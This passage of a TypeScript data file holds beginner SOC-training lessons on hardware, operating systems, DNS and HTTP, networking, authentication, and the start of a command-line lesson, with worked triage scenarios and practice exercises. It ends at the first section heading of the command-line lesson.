// ============================================================
// BlueTeamDeck SOC Simulator — Academy M0 · IT and Computing Foundations
// (2026 curriculum upgrade, v93)
//
// Eight beginner-first lessons that take a learner from "never
// studied computers or security" to ready for SOC-101 M1. They
// are ONE canonical set authored once and shared: SOC-101 starts
// with them; the specialist tracks (NET/CLOUD/DET/CTI-401)
// reference them as prerequisites through their module briefs —
// no duplicate records, per the one-canonical-lesson rule.
//
// Ids are m0-01..m0-08 (never renumbered; progress is keyed by id).
// Quiz bank entries (5 questions each, server-side answers) live
// in the same file so the aggregator can merge them ahead of the
// core banks like the v56 upgrade does.
// ============================================================

import type { TrackLesson } from './academy-types'
import type { QuizBankEntry } from './academy-quiz-types'

export const M0_LESSONS: TrackLesson[] = [
  // ----------------------------------------------------------
  {
    id: 'm0-01', title: 'Computer fundamentals: hardware, software and how a machine actually works', mins: 12,
    objectives: [
      'Name the main hardware parts of a computer and say what each one does in one plain sentence.',
      'Explain the difference between memory (RAM) and storage (disk) and why the distinction matters.',
      'Describe what a process is and why a running program is not the same as the program file on disk.',
      'Distinguish system software, applications and services with everyday examples.',
      'Connect each concept to security work: what an attacker targets and what telemetry sees.',
    ],
    sections: [
      {
        h: 'The machine on your desk, part by part',
        md: `A computer is a box that follows instructions extremely fast, plus parts that remember things. The **CPU** (central processing unit) is the part that actually executes instructions — every click you make becomes billions of tiny operations it performs each second. **RAM** (random-access memory) is the machine's working desk: fast, temporary space holding the programs and data in use right now. **Storage** (a disk or SSD) is the filing cabinet: slower but permanent, holding your files, your programs and the operating system itself when the power is off. The **motherboard** connects everything, the **network card** is how the machine talks to other machines, and **input/output devices** — keyboard, screen, printer — are how it talks to you. That is the whole inventory you need for security work; every attack you will ever investigate ultimately comes down to something instructing a CPU, something held in RAM, something stored on disk, or something sent over the network.`,
      },
      {
        h: 'Memory versus storage — the distinction that never stops mattering',
        md: `**RAM is temporary; storage is permanent.** When you open a program, the machine copies it from storage into RAM and the CPU works on that copy. Close the program or switch the power off, and RAM is wiped — which is exactly why restarting a machine makes so many problems disappear: whatever was living in RAM is gone. Files on storage survive reboots, power cuts and logouts. Two security consequences follow. First, **live analysis and disk analysis see different things**: malware running only in RAM leaves no file on disk to scan, and evidence in RAM (like passwords and encryption keys in use right now) evaporates the moment a machine restarts — a first responder who reboots a compromised machine can destroy the very evidence the investigation needed. Second, **disk space is finite and auditable**: files have names, sizes and timestamps, so "what is on this machine" is a question with an answer, while "what was in RAM at 03:00 last night" is often unanswerable after the fact.`,
      },
      {
        h: 'Programs, processes and services',
        md: `A **program** is a file on disk — a recipe waiting to be cooked. A **process** is a running instance of that program: the recipe actively being cooked, with its own slice of RAM, its own process ID (PID) and its own record in the system's process table. Open the same program three times and you have three processes from one program file. A **service** is a special kind of process that runs in the background without anyone logged in — the print spooler waiting for jobs, the database engine answering queries at 4 a.m., the update checker. Services are the quiet workhorses, and they matter to you disproportionately: an attacker who turns a service into their foothold gets a presence that survives reboots and needs no user sitting at the screen. When you later read endpoint telemetry like "process 4172 launched by service X", you will know exactly what that sentence means: a background worker spawned a running program, and nobody clicked anything.`,
      },
      {
        h: 'Normal versus suspicious — first calibration',
        md: `Before you ever label anything suspicious, you need a feel for normal. A healthy machine runs dozens of processes at idle, uses a modest slice of RAM per program, writes files with sensible names in expected places, and talks to the network when you ask it to. Suspicious tends to rhyme across cases, even at this early stage: a process whose name is a near-miss of a legitimate one (svchost versus scvhost), a program writing files into a folder no program should touch, a machine suddenly using its CPU at full tilt while "idle", or traffic flowing at 3 a.m. when no user is present. Hold the comparison loosely for now — the point of the next lessons is to sharpen it with real artifacts — but build the habit immediately: **evidence first, verdict second**, and unusual is not automatically malicious.`,
      },
    ],
    tips: [
      'RAM forgets, storage remembers — and restarting a compromised machine wipes the RAM evidence an investigator needs. When responding, capture first, reboot second.',
      'A program is the file; a process is the running copy. Endpoint telemetry talks about processes, so translate every alert into "what file launched this running thing?"',
      'Services run with nobody logged in. An attacker hiding inside a service survives reboots and works nights — background persistence is the classic foothold.',
      'Near-miss filenames (scvhost for svchost, chr0me for chrome) are the oldest trick in the book and still work. Read names character by character.',
    ],
    worked: {
      scenario: 'A help-desk analyst reports WKSTN-FIN-04 feels sluggish at 10:15 UTC and is about to reboot it before opening a ticket. EDR shows PID 4172 (`scvhost.exe`) consuming 92% CPU from `C:\\Users\\mchen\\AppData\\Local\\Temp`.',
      steps: [
        { action: 'Stop the reboot', detail: 'RAM holds volatile process memory, decrypted strings, and live sockets — rebooting erases that picture permanently.' },
        { action: 'Check image path and parent', detail: 'Real `svchost.exe` lives in `C:\\Windows\\System32` spawned by `services.exe` as SYSTEM. `scvhost.exe` under `Temp` spawned by `explorer.exe` is masquerading.' },
        { action: 'Capture state before containment', detail: 'Record PID, full path, SHA-256 hash, open network connections, and parent PID; then isolate rather than power off.' },
      ],
      verdict: 'Escalate as suspected masqueraded binary execution (T1036.005). Keep the host powered on and network-isolated so volatile evidence survives for L2 acquisition.',
    },
    practice: {
      guided: 'Open Task Manager (Windows) or `ps aux` (Linux) on a lab machine, pick three running processes, and write down Name, PID, Parent, Owner, and Full Path.',
      challenge: 'You see `lsass.exe` running from `C:\\ProgramData\\lsass.exe` at 02:30 UTC. Name two immediate checks and state why you must not reboot first.',
    },
    mistakes: [
      "Rebooting a suspicious host first — restarting wipes live RAM evidence (injected code, decrypted strings, open sockets) that disk scans never see.",
      "Trusting a process name alone without checking its full path, parent process, and signer (`scvhost.exe` in Temp is not `svchost.exe` in System32).",
      "Assuming a background service only runs when a user clicks something — attackers favor services because they survive reboots silently.",
    ],
    takeaway: 'A computer is a CPU executing instructions, RAM holding the live working copy, storage remembering everything, and processes — including invisible background services — doing the work. Every security story you will ever read is a story about one of those parts being misused. When telemetry says "process 4172 did something", you now know what a process is, why its parent matters, and why the file on disk is only half the story.',
  },
  // ----------------------------------------------------------
  {
    id: 'm0-02', title: 'Operating system fundamentals: files, users, services and why Windows is the SOC home turf', mins: 14,
    objectives: [
      'Say what an operating system is and list the four jobs it does that security work depends on.',
      'Navigate Windows and Linux file systems and read a full file path out loud correctly.',
      'Explain what a user account means to an OS and what "running with elevated privileges" implies.',
      'Identify services and scheduled tasks as the two background mechanisms attackers abuse for persistence.',
      'Connect OS concepts to the logs you will read later: the OS is the entity writing them.',
    ],
    sections: [
      {
        h: 'What the operating system actually does',
        md: `The **operating system** (OS) is the manager standing between the hardware and everything else: Windows, Linux and macOS are the three you will meet. It does four jobs that security work leans on constantly. It **shares the hardware** — deciding which process gets the CPU next and how much RAM each one holds. It **manages the file system** — the hierarchy of folders and files on storage, with permissions saying who may read or write what. It **manages users** — every login is an identity the OS tracks, with a level of authority attached. And it **logs what happens** — successful and failed logons, file access, process starts — which is where the entire profession of SOC analysis gets its raw material. Windows dominates corporate endpoints and therefore dominates SOC telemetry; Linux dominates servers and most security tooling. You need working comfort in both, and this course teaches the Windows side in depth later — this lesson is the shared vocabulary.`,
      },
      {
        h: 'Files, folders and paths',
        md: `Both major families organize storage as a tree of **folders** (directories) containing files, written as a path from the root. Windows uses drive letters and backslashes: \`C:\\Users\\jchen\\Documents\\report.xlsx\` means "on drive C, inside Users, inside jchen, inside Documents, the file report.xlsx". Linux uses forward slashes from a single root: \`/var/log/auth.log\` means "from the root, into var, into log, the file auth.log". Case sensitivity differs — \`Report.xlsx\` and \`report.xlsx\` are the same file on Windows but two different files on Linux — a classic source of confusion when you move between worlds. Certain folders are load-bearing: \`C:\\Windows\\System32\` holds the operating system's own vital files (tampering there is a five-alarm signal), and Linux \`/etc\` holds system configuration, \`/tmp\` is scratch space any process may write (and therefore a favorite malware landing spot). Reading a path aloud correctly is a real interview skill: every senior analyst has caught an attack because they noticed a file "in the wrong part of the tree".`,
      },
      {
        h: 'Users, privileges and the administrator line',
        md: `To the OS, a **user account** is an identity with a level of authority: files, processes and logons all belong to one. A standard user can use their own files and run ordinary programs. An **administrator** (Windows) or **root** user (Linux) can change the system itself: install software, alter any file, create and delete other users, disable protections. **User Account Control** on Windows is the prompt that temporarily elevates you — the "Are you sure?" dialog that appears when a task needs the big keys. The security meaning is direct: an attacker operating as a standard user can hurt that user's files; an attacker holding administrator privileges owns the machine — and can erase the logs you would investigate them with. That asymmetry is why "did this activity require elevation?" is a question you will ask for the rest of your career, and why logon events record which privileges were attached.`,
      },
      {
        h: 'The invisible workforce: services and scheduled tasks',
        md: `Two mechanisms let work happen without anyone logged in. A **service** (Windows) or **daemon** (Linux) is a background process the OS starts automatically — the print spooler, the time synchronizer, the database engine. A **scheduled task** (Windows Task Scheduler, Linux cron) is an instruction of the form "run this program at this time" — backups at 02:00, updates on Sundays. Both are legitimate and essential, and both are the classic targets for **persistence**: an attacker who installs a new service or a malicious scheduled task survives reboots and reclaims their foothold after cleanup. When you later see "scheduled task created: UpdateCheck, runs hourly, points to C:\\Users\\Public\\update.exe", every part of that sentence should tingle — wrong folder for an updater, odd name, and a persistence mechanism being written.`,
      },
      {
        h: 'Normal versus suspicious on an operating system',
        md: `Normal: a machine boots to 60-120 processes owned by the OS, signed vendors and the user; scheduled tasks carry Microsoft or vendor names; services run from \`C:\\Windows\\System32\` or vendor folders. Suspicious rhymes: processes launched from \`C:\\Users\\...\\AppData\\Temp\` or \`C:\\Windows\\Temp\` (program files do not live in temp folders); services pointing into user-writable paths; a scheduled task that did not exist yesterday; scripts (files ending .ps1, .bat, .vbs) launching from document folders. The pattern to internalize is **placement and provenance** — what is running, from where, created by whom, signed by whom. You will spend the rest of this course adding specific signatures to that instinct.`,
      },
    ],
    tips: [
      'Read paths aloud by segment — "C, Users, jchen, Documents, report.xlsx". Misreading a path is misreading the whole case; placement is evidence.',
      'Temp folders are for scratch, not for programs. Anything executing from a Temp/AppData path deserves the question "who put this here?"',
      'Administrator versus standard user is the difference between "this user is compromised" and "this machine is owned" — always ask which one the attacker holds.',
      'Services and scheduled tasks are reboot-proof persistence. New ones appearing on a machine are high-value investigation starting points.',
      'Linux /tmp and Windows Temp are the same concept: world-writable scratch. Malware loves landing there precisely because no one audits scratch.',
    ],
    worked: {
      scenario: 'System log shows Event ID 7045 registering service `Windows Update Helper` with `ImagePath: C:\\Users\\Public\\wupdate_svc.exe` set to `auto start` as `LocalSystem` at 03:14 UTC.',
      steps: [
        { action: 'Distrust the display name', detail: 'Anyone with admin privilege can name a service `Windows Update Helper`. Inspect `ImagePath` and signer first.' },
        { action: 'Read the privilege & start type', detail: '`auto start` ensures reboot persistence; `LocalSystem` gives unrestricted control over the entire OS.' },
        { action: 'Correlate the channel', detail: 'Check System 7045 alongside Security 4697 (if enabled), 4624 logons, and file creation time for `wupdate_svc.exe`.' },
      ],
      verdict: 'True-positive persistence indicator (T1543.003). Quarantine/isolate, collect the binary hash, and investigate how the actor obtained admin rights to install a service.',
    },
    practice: {
      guided: 'Compare Windows System Event 7045 vs Security Event 4697 and list the exact directory where legitimate OS binaries normally reside.',
      challenge: 'A developer claims a new scheduled task pointing to `C:\\Users\\Public\\sync.ps1` is benign. List three pieces of evidence that would confirm or refute that claim.',
    },
    mistakes: [
      "Confusing Windows Event 7045 (System log) with Security Event 4697 (Security log) — or blaming Sysmon for Event IDs it never emits.",
      "Ignoring who owns a scheduled task or service; SYSTEM-level persistence created by a standard user account is a high-signal anomaly.",
      "Treating every strange file path under AppData or Temp as malware without checking patch/change tickets and binary signatures.",
    ],
    takeaway: 'The OS shares the hardware, manages files and permissions, tracks user identities with authority levels, and writes the logs you will live in. Files live in trees you can read; users sit on a privilege ladder whose top rung owns the machine; services and scheduled tasks keep work alive with nobody watching — which is exactly what an attacker wants too. Every Windows event you will ever read is the OS reporting on one of these mechanisms doing its job or being abused.',
  },
  // ----------------------------------------------------------
  {
    id: 'm0-03', title: 'How the Internet works: clients, servers, DNS and the web in plain language', mins: 14,
    objectives: [
      'Describe the client-server model and correctly identify which side a browser, mail app and web server are.',
      'Follow a URL from typing to rendered page through DNS, TCP and HTTP in order.',
      'Explain what DNS does and why "DNS resolution" appears in nearly every investigation.',
      'Distinguish HTTP from HTTPS and state precisely what the padlock does and does not prove.',
      'Recognize the network shapes of normal browsing versus suspicious destinations.',
    ],
    sections: [
      {
        h: 'Clients, servers and the conversation',
        md: `The Internet runs on one simple relationship: a **client** asks, a **server** answers. Your browser is a client — it sends a request ("give me this page") and waits. A web server is a program on some machine whose entire job is to answer those requests. The same shape covers almost everything: your mail app is a client asking a mail server; your update checker is a client asking an update server; the chat app on your phone is a client of a chat server. Machines are not permanently one or the other — the roles describe the conversation, not the hardware. When a SOC report says "the endpoint connected to a known-malicious server", the underlying picture is exactly this: some process on a machine asked, and a machine somewhere answered. Your job later will be asking who asked, what they asked for, and who answered.`,
      },
      {
        h: 'What happens when you press Enter',
        md: `Type a URL and press Enter, and a fixed sequence unfolds. **1. DNS lookup** — the browser needs the server's address. It asks a DNS resolver to translate the human name (\`portal.company.com\`) into a machine address (an IP like \`203.0.113.25\`). **2. Connection** — the client opens a connection to that address (a TCP handshake: SYN, SYN-ACK, ACK — three small packets that say "ready?" / "ready" / "agreed"). **3. Request** — the client sends an HTTP request: a method (GET means "read this", POST means "here is data"), the path, and headers carrying details like the browser identity. **4. Response** — the server answers with a status code (200 means success, 404 means "no such page", 302 means "it moved, go here instead") and the content itself. **5. Render** — the browser assembles the page, usually requesting images, scripts and styles as additional fetches. Five steps, under a second, millions of times a day. Every phishing page, malware download and command-and-control channel you will investigate is a variation on this same five-step dance — which is why understanding it is non-negotiable.`,
      },
      {
        h: 'DNS: the Internet phone book',
        md: `Humans remember names; machines route to addresses. **DNS** (Domain Name System) is the translation layer — a worldwide hierarchy of servers that answers "what is the address for this name?" Records do more than translation: an **A record** maps a name to an IPv4 address, an AAAA to an IPv6 address, an MX says which server receives mail for a domain, and a **CNAME** is an alias pointing one name at another. The detail that matters for investigations: **a domain name can be looked up, and the answer changes over time**. A domain registered 6 days ago is a strong phishing signal regardless of how professional the site looks; a domain that resolved to five different addresses this week may be a fast-flux attack infrastructure; and the reverse question — "what other domains resolved to this same address?" — is a classic pivoting technique. DNS logs record every translation a machine requested, which is why "check the DNS" appears in nearly every investigation you will ever run.`,
      },
      {
        h: 'HTTP, HTTPS and what the padlock actually proves',
        md: `**HTTP** is the plain protocol of the web: requests and responses as readable text. Anyone who can observe the traffic can read it — passwords included. **HTTPS** is the same protocol inside an encrypted tunnel (**TLS**, the successor to SSL): client and server negotiate encryption first, then speak HTTP inside it. Observers can still see that machine A talked to machine B, how much and when — but not the content. The padlock in the address bar means exactly one thing: **the connection is encrypted**. It does NOT mean the site is legitimate. Attackers get certificates for their own domains routinely — a phishing site can wear a valid padlock, which is why "but it said secure!" appears in so many user reports. Certificate authorities issue certificates to whoever proves domain control, honest or not; the padlock proves encryption, not honesty. Treat the padlock as a table stake, never as a verdict.`,
      },
      {
        h: 'Normal versus suspicious network behavior',
        md: `Normal workstation traffic rhymes: a handful of DNS lookups for well-known domains, connections on the standard ports (443 for HTTPS, 80 for HTTP), bursts of activity while a human works and near-silence overnight. Suspicious tends to differ in shape, not just destination: connections at regular intervals to the same unfamiliar address (a heartbeat — the signature of malware checking in, called beaconing, covered properly in the networking module), DNS lookups with long random-looking names (malware encoding data inside the lookups), traffic to freshly registered domains, or a machine uploading far more than it downloads. The comparison table below is your first calibration pass — later modules replace these rules of thumb with measurable ones.`,
      },
      {
        h: 'Hands-on: read one request',
        md: `Take a real request and read it. In your browser, open developer tools (F12), the Network tab, reload any page and click the first row. Read it top to bottom: the URL and method (GET), the status (200), and the headers — User-Agent naming the browser, Host naming the site, Content-Type describing the answer. Nothing here is exotic; this is the raw shape of the web. In the Training Lab later you will read captured versions of exactly this traffic, with one row hiding a malicious fetch — and the skill being tested is whether you can pick it out of a crowd of normal rows.`,
      },
    ],
    tips: [
      'The padlock proves encryption, never legitimacy. Free certificates mean any phishing site can display one — domain age and identity prove trust, not TLS.',
      'DNS logs are a diary of every place a machine asked to go. When in doubt, check DNS first — it is usually the cheapest, most complete record.',
      'A domain registered days before a campaign is the single cheapest phishing tell. WHOIS age beats every visual inspection of the page.',
      'Beaconing is rhythm: same destination, regular intervals, small payloads. Regularity is the tell — humans are messy, machines tick.',
      'Read requests top to bottom: method, path, status, headers. Every web attack investigation is this skill at speed.',
    ],
    worked: {
      scenario: 'A user clicks an invoice link with a green browser padlock (`https://login-m365-secure.example/auth`). Endpoint DNS logs show the domain resolved 11 seconds before a risky sign-in alert fired.',
      steps: [
        { action: 'Separate encryption from trust', detail: 'Valid TLS certificates are free and automated — the padlock only proves traffic is encrypted to *whoever* registered that domain.' },
        { action: 'Inspect DNS & domain age', detail: 'Passive DNS and WHOIS show the look-alike domain is 4 days old — far younger than any legitimate Microsoft portal.' },
        { action: 'Pivot past the click', detail: 'DNS and proxy logs prove navigation, not credential entry; inspect Entra ID `SigninLogs` for follow-on auth from a new ASN.' },
      ],
      verdict: 'Confirmed phishing lure navigation (T1566.002). Check whether credentials or session tokens were captured and block the domain across both IPv4 and IPv6 controls.',
    },
    practice: {
      guided: 'Trace the five steps of loading `https://example.org` (DNS → TCP/QUIC → TLS → HTTP GET → render) and note which log source sees each step.',
      challenge: 'If a workstation uses DNS-over-HTTPS (DoH), explain why a perimeter port-53 tap returns zero hits and which telemetry source replaces it.',
    },
    mistakes: [
      "Thinking a green HTTPS padlock means a website is trustworthy — phishing sites get valid TLS certificates in minutes; HTTPS only encrypts transit.",
      "Skipping DNS logs because HTTP content is encrypted — DNS queries and TLS SNI still reveal where a host went and when.",
      "Treating one unusual domain visit as C2 without checking query cadence, payload rhythm, and whether other hosts also resolved it.",
    ],
    takeaway: 'The web is a five-step conversation — resolve the name, connect, request, respond, render — and every web-borne attack is an abuse of one of those steps. DNS translates names to addresses and leaves a diary behind; HTTPS encrypts content but not the existence of conversations; the padlock proves encryption, not honesty. Normal traffic has a human rhythm; malware traffic has machine rhythm. You will spend this course learning to hear the difference.',
  },
  // ----------------------------------------------------------
  {
    id: 'm0-04', title: 'Networking fundamentals: addresses, ports, protocols and the gear between', mins: 15,
    objectives: [
      'Explain what an IP address and a port are, and read an address:port pair correctly.',
      'Describe what routers and switches each do and where each appears in telemetry.',
      'Name the protocols you will meet weekly and identify each by its port.',
      'Read a netstat-style connection line and say what it means.',
      'Recognize scanning and beaconing shapes in connection lists.',
    ],
    sections: [
      {
        h: 'Addresses and ports: street address and apartment number',
        md: `Every machine on a network has an **IP address** — its street address (IPv4 looks like \`192.168.1.24\`; IPv6 is the longer successor format). A **port** is the apartment number: a number from 1 to 65535 identifying which program on that machine should receive the traffic. The pair \`203.0.113.7:443\` means "machine 203.0.113.7, program listening on port 443". Ports matter because they are conventional: web servers listen on 80 (HTTP) and 443 (HTTPS), mail servers on 25 and 587 (SMTP sending), 110/995 (POP3 retrieving), 143/993 (IMAP retrieving), DNS on 53, Windows file sharing on 445, remote desktop on 3389, SSH on 22. The conventions let you read a connection log like a sentence — "this machine talked to that machine's file-sharing service" — and they give attackers a language too: port scanning is knocking on every apartment door to see who answers, and finding 3389 open to the Internet is like finding the server room door on a public street.`,
      },
      {
        h: 'Switches and routers: local versus between',
        md: `A **switch** connects machines inside one local network (one "LAN" — your office floor, one subnet): it learns which device is on which physical socket and hands frames directly to the right one. A **router** connects networks to each other and chooses the path between them — it is the doorway from your LAN to the Internet, and it usually runs **NAT** (network address translation), rewriting internal private addresses (like 192.168.x.x, reserved for private use) into one public address on the way out. Two consequences for your work. First, **private addresses are not unique worldwide** — thousands of offices use 192.168.1.24 internally, so an IP in telemetry only means something in context (which network saw it?). Second, **the router and the switch see different evidence**: traffic within the office passes the switch but never the router; traffic to the Internet passes both. When an investigation needs "everything this machine did", the answer depends on which box recorded what — a theme the NET-401 specialist track develops into a full craft.`,
      },
      {
        h: 'Protocols: the languages machines speak',
        md: `A **protocol** is an agreed message format — grammar plus vocabulary — so two programs that have never met can cooperate. **TCP** (Transmission Control Protocol) is the reliable one: it establishes a connection with the three-packet handshake, numbers every byte, retransmits losses, and closes politely. Web, mail, SSH and file transfer ride on TCP. **UDP** (User Datagram Protocol) is the fast, careless one: fire the packet, hope it arrives, no handshake, no retransmit — right for live audio and video, where arriving late is worse than arriving never. DNS uses UDP for ordinary lookups (tiny question, tiny answer) and TCP for large answers. On top of those transport languages sit the application ones you already met: HTTP(S) for the web, SMTP/IMAP/POP3 for mail, SSH for remote administration, SMB for Windows file sharing, RDP for Windows remote desktop. Fluency here is not academic — when telemetry says "SMB connection to a workstation at 02:14", the fluent reading is "something used Windows file sharing, in the middle of the night, machine to machine" and the follow-up questions write themselves.`,
      },
      {
        h: 'Reading a connection list',
        md: `The classic endpoint artifact is a connection table, and every operating system ships a tool for it (Windows \`netstat -ano\`, Linux \`ss\` or \`netstat\`). One line, four fields: protocol, local address:port, remote address:port, state. \`TCP 192.168.1.24:52341 → 198.51.100.9:443 ESTABLISHED\` reads: this machine, from its own port 52341, holds an open connection to the HTTPS service on 198.51.100.9. Note the asymmetry of the ports — the local side is a high "ephemeral" port (a fresh number per connection, typically 49152-65535) while the remote side is the conventional service port. That asymmetry is how you tell who asked whom: the side with the ephemeral port initiated. State names tell the story of the handshake: LISTEN means a service waiting for callers, ESTABLISHED means a live conversation, TIME_WAIT is a closed connection's polite afterglow. In the lab you will sort a full connection table and flag the lines that deserve a second look.`,
      },
      {
        h: 'Scanning and beaconing — the two shapes you must know',
        md: `Two traffic shapes cover a remarkable share of all network investigations. **Scanning**: one machine touching many addresses or ports in rapid succession — someone is mapping the neighborhood, knocking on doors to inventory what answers. Legitimate versions exist (your own vulnerability scanner, an asset inventory job — context decides), but unsolicited scanning is reconnaissance, kill-chain stage one. **Beaconing**: one machine touching one external address at regular intervals — a heartbeat. Normal human traffic is bursty and irregular; malware checking in with its operator ticks like a clock, because the check-in is scheduled, not chosen. Same destination, similar payload sizes, metronome timing — that regularity is the single most recognizable signature in network defense, and the full technique (measuring jitter, interval histograms) belongs to your later networking modules. For now: bursts are human, ticks are machines, and maps are scouts.`,
      },
    ],
    tips: [
      'Read address:port as "machine, program". 203.0.113.7:445 is not just a socket — it is the file-sharing service of a specific machine.',
      'The ephemeral-port side initiated the conversation. When sorting connections, ask which side owns the big random port.',
      'Private ranges (192.168.x, 10.x, 172.16-31.x) repeat in every network on Earth — always ask "which network recorded this?" before treating an IP as identity.',
      'Bursts are humans, ticks are malware. Regular intervals to one unfamiliar destination is the classic beaconing shape.',
      'Port 3389 (RDP) exposed to the Internet is an open wound — no legitimate small network does this, and every attacker scanner checks for it daily.',
    ],
    worked: {
      scenario: 'A workstation (`10.10.14.22`) shows an ESTABLISHED flow to `198.51.100.77:443` repeating every 60s (±2s) for 2 hours, plus three sequential `SYN_SENT` connections to peer workstations on port `445` at 02:14 UTC.',
      steps: [
        { action: 'Identify the initiator', detail: 'High ephemeral source port (`52341`) targeting `443` marks `10.10.14.22` as the outbound client.' },
        { action: 'Read the shape over time', detail: '140 evenly spaced 60s connections overnight match machine-driven C2 beaconing, not bursty human browsing.' },
        { action: 'Interpret peer SMB attempts', detail: 'Workstation-to-workstation port `445` probes outside admin hosts or change windows indicate internal lateral discovery.' },
      ],
      verdict: 'High-confidence C2 beacon plus lateral SMB reconnaissance. Pivot to the owning process on `10.10.14.22` and check target hosts for Event 4624 Type 3 / 4625.',
    },
    practice: {
      guided: 'From a sample netstat table, label each connection as client-initiated or server-listening using source vs destination port numbers.',
      challenge: 'Explain why a core router firewall log shows zero records of a file transfer between two workstations sharing the same VLAN.',
    },
    mistakes: [
      "Reading ephemeral source ports (49152–65535) as the service being accessed — identify the protocol from the server listening port instead.",
      "Forgetting NAT when pivoting on a public IP — one office egress IP can hide hundreds of internal workstations until you check firewall/DHCP logs.",
      "Confusing horizontal port scans (many hosts, one port) with vertical scans (one host, many ports) or steady C2 beaconing (one host, one target, fixed interval).",
    ],
    takeaway: 'IP addresses name machines; ports name programs; protocols are the agreed languages between them. Switches wire the local network, routers bridge networks and rewrite addresses on the way. A connection table reads like a diary — protocol, local, remote, state — and its two most important shapes are scans (one source, many targets, mapping) and beacons (one source, one target, ticking). You now hold the vocabulary every later module builds evidence with.',
  },
  // ----------------------------------------------------------
  {
    id: 'm0-05', title: 'Users, accounts and permissions: authentication, authorization and access', mins: 12,
    objectives: [
      'Distinguish authentication (who you are) from authorization (what you may do) with concrete examples.',
      'Explain passwords, MFA and why session tokens exist — and what each proves.',
      'Describe permissions and groups, and the blast-radius meaning of least privilege.',
      'Define a session and explain why an active session is a key that survives the login.',
      'Read a sign-in event and state precisely what it does and does not prove.',
    ],
    sections: [
      {
        h: 'Two different questions: who, and may',
        md: `Security systems ask two questions constantly, and confusing them ruins investigations. **Authentication** answers "who are you?" — a password, a biometric, a token, something that establishes identity. **Authorization** answers "what is this identity allowed to do?" — may this user read the finance share, reset passwords, log on to the payment server? A user can authenticate perfectly and be authorized for nothing; a powerful account can be authorized for everything and never authenticate (a disabled account). The third pillar, **accounting** (or auditing), records what actually happened — the logs you will spend your career reading. Together: AAA. Keep the questions separate and a large class of analysis errors becomes impossible: "the logon succeeded" is an authentication fact that says nothing about whether the action that followed was authorized, and "the file was written" is an audit fact that does not say the writer authenticated legitimately.`,
      },
      {
        h: 'Passwords, MFA and the token that follows',
        md: `A **password** is a shared secret: something you know. It authenticates badly at scale because humans reuse, choose weakly, and hand secrets to convincing strangers — which is why every serious environment layers **multi-factor authentication (MFA)**: combine something you know (password) with something you have (a phone, a hardware key) or something you are (fingerprint). An attacker needs both factors, which stops most credential abuse cold. But logging in a thousand times a day is absurd, so after a successful authentication the system issues a **session token** — a temporary key meaning "this person already proved themselves." The browser holds it and presents it on every subsequent request. That design decision defines modern attacks: **steal the token and you skip the login entirely** — no password to guess, no MFA to satisfy. The token IS the session. This is the mechanic behind the infostealer economy you will study later, and why "revoke all sessions" is the first containment move for identity compromise, before any password reset.`,
      },
      {
        h: 'Permissions, groups and least privilege',
        md: `**Permissions** attach to identities and say what they may touch: this file is readable by these users, that folder is writable by the finance team, only Domain Admins may change domain policy. Administering per-user permissions for thousands of files is unmanageable, so real systems use **groups**: membership carries authority (Finance, Helpdesk, Domain Admins), and permissions attach to groups. The security principle that governs all of it is **least privilege**: every identity gets the minimum access needed for its job — no more. The reason is **blast radius**: the damage a compromised account can do is capped by what that account can reach. A compromised standard user loses that user's files; a compromised domain administrator loses the company. When you later read "attacker added account to Domain Admins group", you are reading the moment the blast radius went from one desk to the whole building — which is why group-membership changes are among the most-watched event types in existence.`,
      },
      {
        h: 'What a sign-in event actually tells you',
        md: `A sign-in record typically carries: the account, the time, the source address, the result (success or failure), the method (password, MFA satisfied, token) and sometimes the device. Read it as a claim, not a proof. A **successful sign-in** means "someone presented valid credentials" — it does NOT prove the legitimate human was present. The credentials could be stolen, the session token replayed, the MFA fatigued into approval. A **failed sign-in** is usually noise: a typo, an expired password, a phone caching old credentials. Patterns beat single events — one failure is a typo, five hundred failures across five accounts in ten minutes is password spraying, and success on the 499th attempt is the sound of an attack landing. The habit to build now: every time you read a successful authentication, ask "does everything else about this record — the hour, the place, the device — agree with the human story?"`,
      },
    ],
    tips: [
      'Never say "the logon succeeded, so it was the user." Say "someone presented valid credentials" — then check where from, what hour, what device.',
      'A session token is a key that survives the login. Stealing it skips both password and MFA — which is why session revocation precedes password reset in containment.',
      'Blast radius is decided by authorization, not authentication. The question after any compromise: what could this account reach?',
      'Groups are how authority moves. Membership changes in privileged groups are among the highest-signal events in the entire SOC queue.',
      'Failure patterns are evidence: one is a typo, hundreds are a spray. Always ask for the pattern, not the single line.',
    ],
    worked: {
      scenario: 'Entra ID logs a successful MFA sign-in for `mchen@corp.example` from her compliant Windows laptop at 08:11 UTC, then a second valid session for the same user from an unmanaged Linux host (`203.0.113.99`) at 08:13 UTC.',
      steps: [
        { action: 'Recognize session replay', detail: 'Two valid sessions with mismatched OS, compliance state, and ASN within 165 seconds indicate stolen cookie/token replay (AiTM).' },
        { action: 'Apply the right containment order', detail: 'Password reset alone leaves stolen tokens active — REVOKE active sessions and refresh tokens FIRST, then reset password.' },
        { action: 'Audit post-access persistence', detail: 'Check `AuditLogs` for newly registered MFA methods or OAuth app consents, and `Purview Audit` for mailbox forwarding rules.' },
      ],
      verdict: 'Confirmed account takeover via session-token replay (T1550.004). Execute revocation-before-reset, inspect MFA methods, and notify the user out-of-band.',
    },
    practice: {
      guided: 'Write down one concrete example where authentication succeeds but authorization correctly denies access (403 / Access Denied).',
      challenge: 'A colleague resets the password of a phished user and closes the ticket. Explain the exact security gap left open and how to close it.',
    },
    mistakes: [
      "Treating a successful sign-in (authentication) as proof the user is authorized or benign — stolen session tokens skip password and MFA prompts completely.",
      "Disabling MFA alerts when a user reports \"probably just me\" without verifying the source IP, device state, and sign-in location.",
      "Granting standing admin rights instead of least privilege/just-in-time access — broad permissions turn one phished account into a domain incident.",
    ],
    takeaway: 'Authentication proves who; authorization decides what; accounting records what happened. Passwords establish identity, MFA hardens it, and the session token that follows is a key attackers would rather steal than earn. Least privilege caps blast radius, groups move authority, and a successful sign-in is a claim requiring corroboration — not a conclusion. These distinctions are the load-bearing walls of every identity investigation you will ever run.',
  },
  // ----------------------------------------------------------
  {
    id: 'm0-06', title: 'Command-line fundamentals: CMD, PowerShell and the Linux shell for absolute beginners', mins: 15,
    objectives: [
      'Open a terminal on Windows and Linux and explain why defenders live there.',
      'Run the core navigation and inspection commands and read their output.',
      'Explain what a script is and why script files are both a tool and an attack vehicle.',
      'Read a simple command line and describe what it would do.',
      'Practice safely, with the mindset that commands have consequences.',
    ],
    sections: [
      {
        h: 'Why the command line is the defender’s home',
